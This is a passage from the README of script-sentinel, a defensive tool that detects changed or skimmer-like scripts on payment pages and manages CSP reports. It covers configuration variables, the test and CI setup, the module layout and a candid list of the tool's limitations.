| `SENTINEL_OTEL_SAMPLE_RATIO` | `1.0` | Share of new traces recorded; requests arriving with a sampled `traceparent` are always recorded |
| `SENTINEL_USER_AGENT` | `script-sentinel/<version> (+https://github.com/xeeshan16/script-sentinel)` | User-Agent for fetches; the part before the first `/` is the robots.txt product token |
| `SENTINEL_FETCH_TIMEOUT_SECONDS` | `10` | Deadline for one page, including redirects and robots.txt |
| `SENTINEL_MAX_PAGE_BYTES` | `2097152` | Larger pages are reported as `too_large` instead of parsed |
| `SENTINEL_MAX_SCRIPT_BYTES` | `5242880` | Larger external scripts are reported as `too_large` instead of hashed |
| `SENTINEL_MAX_REDIRECTS` | `5` | Redirect hops per page or script |
| `SENTINEL_BLOCK_PRIVATE_ADDRESSES` | `false` | Refuse script downloads and headless-browser requests off a site's own origins, and webhook deliveries (and registrations), to private, loopback, link-local and other non-public addresses. Off so the local demo works; `true` in `compose.yaml`; turn it on in production |
| `SENTINEL_PRIVATE_ADDRESS_ALLOWLIST` | none | Comma-separated CIDRs (or addresses) that stay reachable with the guard on, e.g. an internal webhook receiver's network |
| `SENTINEL_SCAN_CONCURRENCY` | `4` | Pages fetched at once during a scan |
| `SENTINEL_CSP_MAX_BODY_BYTES` | `65536` | Larger report requests get `413` (1 KiB to 1 MiB) |
| `SENTINEL_CSP_MAX_REPORTS_PER_REQUEST` | `100` | Reports read from one batch; the rest are dropped as `batch_limit` |
| `SENTINEL_CSP_REPORTS_PER_MINUTE` | `600` | Sustained reports accepted per site per minute, per API process unless the limits are shared |
| `SENTINEL_CSP_BURST` | `300` | Reports a site may send at once; at least the batch limit |
| `SENTINEL_CSP_LIMIT_LEASE` | `10` | With the database store: tokens a replica takes from a site's budget at a time (about one round trip per this many reports; at most this many per site per replica sit unspent). Capped at the burst |
| `SENTINEL_CSP_MAX_GROUPS_PER_SITE` | `10000` | Distinct violation groups kept per site; new ones beyond it are dropped as `group_limit` |
| `SENTINEL_CSP_INGEST_MODE` | `direct` | `direct` (write in the request), `buffered` (in-process buffer, batched) or `kafka` (publish; `sentinel csp consume` writes) |
| `SENTINEL_CSP_BUFFER_MAX_REPORTS` | `50000` | Reports the buffer holds before the collector answers `503` |
| `SENTINEL_CSP_FLUSH_REPORTS` | `1000` | Flush as soon as this many reports are waiting |
| `SENTINEL_CSP_FLUSH_INTERVAL_SECONDS` | `1.0` | Flush at least this often (doubled per failed flush, up to 60 s) |
| `SENTINEL_CSP_ROLLUP_RETENTION_DAYS` | `62` | Hourly rollups older than this are pruned; comparing a window with the one before needs twice the window |
| `SENTINEL_PUBLIC_URL` | none | Where browsers reach this service; suggested policies send reports to its collector (`/v1/reports/csp/{site}`) |
| `SENTINEL_KAFKA_BOOTSTRAP_SERVERS` | none | `host:port[,host:port…]`; required in kafka mode and for `sentinel csp consume` |
| `SENTINEL_KAFKA_TOPIC` | `sentinel.csp-reports` | Topic for the report queue |
| `SENTINEL_KAFKA_CONSUMER_GROUP` | `script-sentinel` | Consumer group, and the key the applied offsets are stored under |
| `SENTINEL_KAFKA_SEND_TIMEOUT_SECONDS` | `5` | How long a request waits for the broker before `503` |
| `SENTINEL_WORKER_POLL_SECONDS` | `30` | How often `sentinel worker` looks for due scans and deliveries |
| `SENTINEL_WORKER_SCAN_CONCURRENCY` | `2` | Sites one worker scans at once |
| `SENTINEL_SCAN_RETRY_BASE_SECONDS` | `300` | First wait after a scheduled scan fails; doubles per failure |
| `SENTINEL_SCAN_RETRY_MAX_SECONDS` | `21600` | Longest wait between retries (never past the site's interval) |
| `SENTINEL_SCAN_FAILURE_ALERT_AFTER` | `3` | Failed scheduled scans in a row before a `scan.failed` alert |
| `SENTINEL_WEBHOOK_TIMEOUT_SECONDS` | `10` | Deadline for one webhook request |
| `SENTINEL_WEBHOOK_MAX_ATTEMPTS` | `8` | Attempts before a delivery is marked failed |
| `SENTINEL_WEBHOOK_RETRY_BASE_SECONDS` | `30` | First wait after a failed delivery; doubles per attempt (or the endpoint's `Retry-After`, if longer) |
| `SENTINEL_WEBHOOK_RETRY_MAX_SECONDS` | `3600` | Longest wait between deliveries |
| `SENTINEL_WEBHOOK_KEYS` | none | Keys that encrypt webhook URLs and secrets at rest: `ID=BASE64` entries (32 random bytes each, from `sentinel webhooks keygen`), comma- or newline-separated; the first encrypts, the rest only decrypt (rotation). An entry can be `ID=vault:v1:…` or `ID=aws-kms:…` instead, a key wrapped by Vault Transit or AWS KMS |
| `SENTINEL_WEBHOOK_KEYS_FILE` | none | A file with the same entries, one per line (a Docker or Kubernetes secret); not together with `SENTINEL_WEBHOOK_KEYS` |
| `SENTINEL_VAULT_ADDR` | none | Vault or OpenBao whose Transit engine unwraps keyring entries `ID=vault:v1:…` at startup; HTTPS (HTTP only for localhost) |
| `SENTINEL_VAULT_TRANSIT_KEY` | none | The Transit key that wraps the keyring's keys; required with `SENTINEL_VAULT_ADDR` |
| `SENTINEL_VAULT_TRANSIT_MOUNT` | `transit` | Where the Transit engine is mounted |
| `SENTINEL_VAULT_TOKEN` | none | The Vault token (`decrypt` on the key for the API and worker) |
| `SENTINEL_VAULT_TOKEN_FILE` | none | A file holding the token, such as the Vault agent's sink; not together with `SENTINEL_VAULT_TOKEN` |
| `SENTINEL_VAULT_AUTH_METHOD` | `token` | `token`, or log in for a token of the process's own with `approle` or `kubernetes` (revoked once the keys are unwrapped) |
| `SENTINEL_VAULT_AUTH_MOUNT` | the method's name | Where the login method is mounted |
| `SENTINEL_VAULT_ROLE_ID` | none | The AppRole role ID |
| `SENTINEL_VAULT_SECRET_ID` | none | The AppRole secret ID |
| `SENTINEL_VAULT_SECRET_ID_FILE` | none | A file holding the secret ID; not together with `SENTINEL_VAULT_SECRET_ID` |
| `SENTINEL_VAULT_KUBERNETES_ROLE` | none | The Vault role for Kubernetes auth |
| `SENTINEL_VAULT_KUBERNETES_TOKEN_FILE` | `/var/run/secrets/kubernetes.io/serviceaccount/token` | The service account token for Kubernetes auth |
| `SENTINEL_VAULT_NAMESPACE` | none | Vault Enterprise or HCP namespace (`X-Vault-Namespace`) |
| `SENTINEL_VAULT_CA_CERT` | none | A PEM CA bundle to verify Vault's certificate with |
| `SENTINEL_VAULT_TIMEOUT_SECONDS` | `5` | Deadline for one Vault request |
| `SENTINEL_AWS_KMS_KEY_ID` | none | An AWS KMS key (id, ARN, `alias/…`) that unwraps keyring entries `ID=aws-kms:…` at startup, instead of Vault; credentials come from the usual AWS chain |
| `SENTINEL_AWS_REGION` | none | The key's region (default: a key ARN's, then `AWS_REGION` or the profile's) |
| `SENTINEL_AWS_KMS_ENDPOINT` | none | Another KMS endpoint, such as a VPC endpoint; HTTPS (HTTP only for localhost) |
| `SENTINEL_AWS_KMS_TIMEOUT_SECONDS` | `5` | Connect and read deadline for one KMS request (retried up to 3 times) |
| `SENTINEL_RENDERER` | `off` | `off` or `playwright`: how sites with `render_pages` load their pages in a browser. Off, they keep the static inventory and the snapshot says rendering was unavailable |
| `SENTINEL_RENDER_TIMEOUT_SECONDS` | `20` | Deadline for a rendered page's load event |
| `SENTINEL_RENDER_SETTLE_SECONDS` | `2` | After the load event, how long to wait at most for the network to go quiet |
| `SENTINEL_RENDER_CONCURRENCY` | `2` | Pages rendered at once per process |
| `SENTINEL_RENDER_BROWSER_PATH` | none | A Chromium binary to use instead of Playwright's own |
| `SENTINEL_RENDER_USER_AGENT` | the browser's own | User-Agent for rendering; the default means pages that serve crawlers different code serve the browser what browsers get |
| `SENTINEL_EXPLAINER` | `builtin` | `builtin` (deterministic, offline) or `llm` (an OpenAI-compatible chat endpoint; advisory, falls back to builtin on failure) |
| `SENTINEL_LLM_BASE_URL` | none | The endpoint's base URL, e.g. `http://localhost:11434/v1`; required for `llm` |
| `SENTINEL_LLM_MODEL` | none | Model name; required for `llm` |
| `SENTINEL_LLM_API_KEY` | none | Sent as a bearer token when set |
| `SENTINEL_LLM_TIMEOUT_SECONDS` | `60` | Deadline for one explanation |
| `SENTINEL_LLM_MAX_INPUT_CHARS` | `12000` | Cap on the evidence sent (the last diff hunks are dropped first) |
| `SENTINEL_EVIDENCE_SIGNING_KEY_FILE` | none | An Ed25519 private key (PKCS#8 PEM) that signs evidence exports from the CLI and the API; keep it away from the database's administrators |
| `SENTINEL_EVIDENCE_SIGNING_KEY_PASSPHRASE` | none | Passphrase of an encrypted signing key; `evidence keygen` encrypts new keys with it |
| `SENTINEL_ACTOR` | login name | Who the CLI records in the audit trail (`--actor` overrides it) |

The default URL's credentials are local-development placeholders; set your own in production.

## Development

```bash
uv sync
uv run ruff check . && uv run ruff format --check .
uv run mypy
uv run pytest --cov

# Also run the suite against PostgreSQL, the Kafka adapters against a broker, and the
# renderer against headless Chromium (SENTINEL_TEST_BROWSER_PATH picks another binary):
export SENTINEL_TEST_DATABASE_URL=postgresql+asyncpg://sentinel:sentinel@localhost:5432/sentinel
export SENTINEL_TEST_KAFKA_BOOTSTRAP=localhost:9092
uv run playwright install chromium && export SENTINEL_TEST_BROWSER=1
uv run pytest -n auto
```

Each test process migrates once: SQLite into a template file that every test copies, and
PostgreSQL into its own database (`sentinel_gw0`, `sentinel_gw1`, … under `-n`, created
next to the configured one, so the role needs `CREATEDB`) that is truncated between tests.
The migrations themselves are tested in `tests/test_migrations.py`.

CI runs the same checks on Python 3.12 and 3.13 against SQLite, PostgreSQL 16 and a
single-node Kafka 3.9 broker, builds the package, smoke-tests the CLI and API against
PostgreSQL, signing in against the example issuer, the buffered and kafka ingest modes, scans the fixture site, and runs the
worker end to end: a baseline tick, the vendor compromised mid-run, a `findings.raised`
alert that the example receiver verifies after one `503` and a retry, and two workers
racing for one due site, of which exactly one scans it. With Chromium installed, it renders
the fixture support page: the four runtime scripts are inventoried with who loaded them,
the first render is a baseline, and compromising the chat UI (which no HTML references)
fails `--fail-on high` with a finding that names its loader. The evidence step exports
the fixture site's evidence after the scans, checks the expected gaps fail
`--fail-on-gaps` with exit 7, verifies the file against the database, catches an edited
copy, and explains the skimmer finding with the built-in explainer.

Scanner tests run against two real HTTP servers on `127.0.0.1` (the shop and a vendor CDN on
another origin) whose pages and scripts the tests change mid-run, plus `httpx.MockTransport`
for timeouts, oversized bodies, odd redirects and broken servers. No test touches the
internet. CI also authorizes the fixture inventory with policies and approvals, checks
that the payment-page gate passes, changes a vendor script in the fixture CDN, and checks
that it is recorded as a new version of the same script, sent back to review, fails the
gate and leaves an intact audit trail. Then it plants a synthetic skimmer in the vendor
script and checks for a `critical` finding with the new host in its diff, exit code 5 from
`--fail-on high`, the audited ack/resolve flow, and that an inline block inserted in front
of the others is one new script. Finally it adds a page that already runs a skimmer and
checks for a `script.suspicious` finding with the hidden host, and runs `sentinel inspect`
on the heuristics corpus (a skimmer fails `--fail-on high`, the PSP library given its own
host passes). The API smoke test posts both example CSP payloads and checks the grouping,
the drop reasons, that no query string was stored, the preflight for an allowed and a
foreign origin, `413` and `415`, and a replay through `sentinel csp ingest`. The ingest
smoke test sends 10,000 reports from `examples/csp_load.py` to a buffered collector and
checks that every one was written and rolled up, then posts a payload in kafka mode and
checks that `sentinel csp consume` writes it once and a second run reads nothing. Once the
fixture inventory is authorized, the scan smoke test checks the suggested policy (the
first-party origin, the CDN, three inline hashes, the reporting endpoint and the SRI
advice for the pinned analytics tag), that `compare` finds the report-only policy blocking
the approved import map while the suggestion blocks nothing approved, that `checklist
--fail-if-not-ready` exits 6 on exactly that and the static nonce, and that a candidate
with the import map's hash clears the checkout.

The ingest tests use an in-memory broker for the consumer's offset handling (redelivery
after a failed broker commit, a batch that fails to apply, unreadable messages, separate
consumer groups) and a stand-in for aiokafka to check what the adapters ask of it; the
real broker test checks a round trip and that a consumer whose broker-side offsets are
gone still starts where the database says.

## Project layout

```
src/script_sentinel/
  app.py            FastAPI app factory, health checks, error mapping
  api/              REST routers and schemas
  cli.py            `sentinel` command line
  config.py         SENTINEL_* settings
  db/               engine, models, migration runner
  migrations/       Alembic environment and versions
  origins.py        origin parsing, normalization and allowlist matching
  sites.py          site and page registry with allowlist invariants
  fetch.py          page fetcher: timeouts, size caps, redirects, robots.txt
  robots.py         RFC 9309 robots.txt parsing and matching
  inventory.py      finds the scripts a browser would run on a page
  headers.py        captures a page's security-relevant response headers
  jstokens.py       JavaScript tokenizer and the normalized form used for hashing
  sri.py            Subresource Integrity values and browser-style checks
  versions.py       body hashing, per-script version history and version diffs
  diff.py           token diff (difflib for small changes, budgeted patience diff for big ones)
  changes.py        change analysis (size, entropy, referenced hosts), severity rules,
                    inline block matching
  heuristics.py     skimmer heuristics: partial evaluation, signals, verdicts
  findings.py       raising findings after a scan; acknowledge, resolve, reopen
  scanner.py        runs a scan and records snapshots, fetches, versions and the inventory
  authorization.py  decisions, policies and the rules that derive each script's status
  audit.py          the hash-chained, append-only authorization audit trail
  csp_reports.py    CSP report schemas, normalization, drop reasons and fingerprints
  violations.py     the batch writer (violation groups and hourly rollups), listing,
                    rolling-window queries and pruning
  ingest.py         ingest modes: buffered sink, queue sink, the effectively-once consumer,
                    message format, in-memory broker
  kafka.py          aiokafka publisher and subscriber (optional dependency)
  ratelimit.py      token buckets: per site for the collector, per address for failed keys
  limitstore.py     the same limits shared through the database: leases, write-through
                    failures, the fallback, pruning
  csp_policy.py     CSP Level 3 as data: parsing, serializing, source matching, script and
                    resource checks, policy diffs and weaknesses
  csp_builder.py    the policy suggestion, the per-script comparison and the rollout
                    checklist
  schedule.py       per-site schedules, retry backoff, failure alerts, advisory locks
  outbox.py         alerts written in the transaction that caused them, fanned out to
                    subscribed webhooks
  webhooks.py       webhook registry, Standard Webhooks signatures, JSON and Slack
                    rendering, the dispatcher (claims, leases, retries), reseal
  sealing.py        the keyring and AES-256-GCM sealing of credentials at rest
  kms.py            the keyring's keys wrapped by Vault Transit: unwrap at startup, wrap,
                    rewrap, wrapped data keys; the key service interface
  aws_kms.py        the same with AWS KMS: entries bound to their id, pinned unwraps,
                    re-encryption from a previous key
  worker.py         the worker loop: due scans, due deliveries, full limit buckets
  render.py         the renderer interface, the Playwright renderer (isolated-world
                    recorder, CDP initiators, the bodies it received), the fake, and
                    merging into the inventory
  cloaking.py       the browser's bodies against the fetcher's: match, differs,
                    volatile, unchecked
  evidence.py       6.4.3 / 11.6.1 evidence: coverage, inventory, checks, digest,
                    verification against the database, the Markdown report
  explain.py        plain-language explanations: the facts, the built-in explainer, the
                    OpenAI-compatible LLM client, storage
  auth.py           API keys: issuing, revoking, checking, roles, site scopes
  oidc.py           people's tokens: checks, the issuer's keys, the role map, the actor
  oidc_login.py     the triage page's sign-in: the provider's endpoints, the code exchange,
                    refreshing and revoking
  triage_sessions.py kept sign-ins: sealed refresh tokens, renewals serialised per
                    session, idle and maximum age, sign-out
  api/auth.py       the per-route role and site-scope checks, the throttle, the actor rule
  api/identity.py   GET /v1/whoami
  triage_ui/        the triage page: HTML, script and styles, served with a strict CSP
  metrics.py        Prometheus metrics (bounded labels) and the ingest gauges
  telemetry.py      OpenTelemetry setup and the tracer the code uses
  netguard.py       the address guard: non-public address rules, a resolving network
                    backend that connects only to checked addresses
examples/
  serve.py          serves the fixture shop and its CDN on two local origins
  fixture-site/     synthetic shop for the quick start and CI
  fixture-cdn/      the "third-party" scripts it loads
  csp-reports/      synthetic report-uri and Reporting API payloads
  csp_load.py       load generator for the report collector
  webhook_receiver.py  a receiver that verifies signatures (demo and CI)
  oidc_issuer.py    a toy identity provider that signs tokens for anyone, with a code
                    flow (demo and CI)
scripts/e2e.sh      end-to-end test against the Compose stack (CI's e2e job)
Dockerfile          the API, worker and CLI image (non-root)
compose.yaml        PostgreSQL, migrations, API, worker; kafka and tracing profiles
compose.e2e.yaml    the e2e extras: the fixture shop and a webhook receiver
tests/              pytest suite (SQLite always, PostgreSQL when configured)
  fixtures/heuristics/  synthetic skimmer and benign corpus with expected verdicts
docs/               PLAN.md, PROGRESS.md and THREAT_MODEL.md
```

## Threat model and limitations

script-sentinel is a detective control: it notices that a script changed or looks like a
skimmer, and keeps the evidence that you were watching. Stopping a script from running is
the job of an enforced CSP and SRI, which the CSP builder helps you get to.
[docs/THREAT_MODEL.md](docs/THREAT_MODEL.md) goes through the assets, the adversaries (a
compromised vendor first), the trust boundaries and each mitigation. The limits worth
knowing before you rely on it:

- **Between scans you are blind.** A change that goes live and is reverted between two scans
  is missed; the CSP collector shows what browsers blocked in the meantime.
- **The heuristics are static analysis.** They can be evaded by someone who reads them, and
  they don't follow data through functions. A verdict says where to look; a person decides.
- **One vantage point.** A script that serves the scanner a clean copy and browsers its
  payload is caught when the page is rendered, but both the browser and the scanner run
  from the same network location, on the same schedule. Cloaking keyed on the client's
  address, its region, a first visit or a time of day isn't caught.
- **Only what it is pointed at.** Unregistered pages, iframes (including a PSP's), inline
  event handlers and code that waits for user interaction are outside the inventory.
- **Database write access is powerful.** The hash-chained trail and the head hash in each
  export catch edits after the fact, but someone who can rewrite the database and every
  stored export can rewrite history. Webhook URLs and secrets are encrypted only when
  `SENTINEL_WEBHOOK_KEYS` is set, and a host that holds the keyring can still read them.
  With the keyring wrapped by Vault Transit or AWS KMS, the running API and worker hold
  the keys in memory, and a token or role allowed to decrypt with the key unwraps them.
- **Keys are bearer tokens.** A leaked key works until it expires or is revoked, within its
  role and sites. The failed-attempt throttle and the CSP rate limit are per API process
  unless `SENTINEL_LIMIT_STORE=database`, and even shared, each replica may allow one extra
  attempt per sync interval. The throttle counts per address, so an attacker spread over
  many addresses gets `SENTINEL_AUTH_FAILURE_BURST` tries from each (guessing a 256-bit
  secret is hopeless anyway; the throttle is about load and noise).
- **A person's token works until it expires.** The service checks tokens, it doesn't ask
  the provider about each one, so removing someone from a group takes effect with their
  next token. Keep token lifetimes short. Names in the trail are as trustworthy as the
  claim behind them: if your provider reassigns email addresses, use `sub`.
- **The address guard is opt-in outside Compose.** With it on, the headless browser's HTTP
  requests go through it, but a `<link rel=preconnect>` hint can still make Chromium open
  a TCP connection (no request is sent), and WebRTC isn't blocked; run the renderer on a
  network that can't reach internal services if that matters.

## What I'd do next

- **More vantage points for the cloaking check:** render from more than one network
  location (a probe that only renders and reports bodies), at varied times.
- **Google Cloud KMS for the wrapped keyring:** behind the same key service interface as
  Vault Transit and AWS KMS, for deployments on Google Cloud.
- **Back-channel logout for triage sessions:** a session ends when the provider stops
  honouring its refresh token, at the next renewal. Accepting the provider's logout tokens
  (OpenID Connect Back-Channel Logout) would end it at once.

## License

[MIT](LICENSE) © 2026 Zeeshan Imdad
